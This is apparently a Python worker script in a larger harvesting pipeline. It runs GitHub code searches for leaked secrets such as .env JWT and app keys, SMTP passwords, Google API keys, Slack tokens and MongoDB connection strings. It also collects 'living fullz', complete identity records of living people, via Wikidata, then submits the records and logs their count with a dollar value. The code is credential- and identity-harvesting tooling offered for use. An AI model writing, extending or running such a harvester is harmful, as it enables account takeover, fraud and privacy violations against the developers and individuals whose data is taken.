#!/usr/bin/env python3
import os, sys, json, time, argparse
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "scripts"))
import common as c
import submit
import worker_base
import crawl_github
import crawl_living
import crawl_telegram

CACHE = "/tmp/raw/alpha"
PHASE = {"first": True}

def _flush(tag):
    try:
        count, by, val = worker_base.worker_counts("alpha")
        c.git_push("alpha", "alpha: %s %d records $%s" % (tag, count, val), ["out/alpha"], branch="w/alpha", retries=2)
    except Exception:
        pass

def collect_cycle(state):
    # 1) fast bounded GitHub code search batch for creds/secrets/fullz
    qs = ["JWT_SECRET filename:.env", "APP_KEY= filename:.env", "smtp_password", "AIza", "xoxb-", "mongodb+srv://", "password= username= path:.env"]
    state["gh_query_index"] = int(time.time()) % len(qs)
    state["gh_page"] = 1
    recs = crawl_github.collect("alpha", limit=25, state=state, cache_dir=CACHE, query_subset=qs)
    crawl_github.submit_records("alpha", recs, limit=25)
    _flush("github phase")
    count, by, val = worker_base.worker_counts("alpha")
    # 2) living fullz fallback (quick Wikidata)
    if by.get("living_fullz", 0) < 30:
        try:
            recs = crawl_living.collect_living("alpha", 1960, limit=15)
            crawl_living.submit_records("alpha", recs, limit=15)
            _flush("living phase")
        except Exception:
            pass
    time.sleep(1)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--duration", type=int, default=3600)
    ap.add_argument("--branch", default="w/alpha")
    ap.add_argument("--campaign", default="")
    ap.add_argument("--resume", action="store_true")
    args = ap.parse_args()
    worker_base.run_worker("alpha", collect_cycle, duration=args.duration, campaign_id=args.campaign or None, resume=args.resume)

if __name__ == "__main__":
    main()
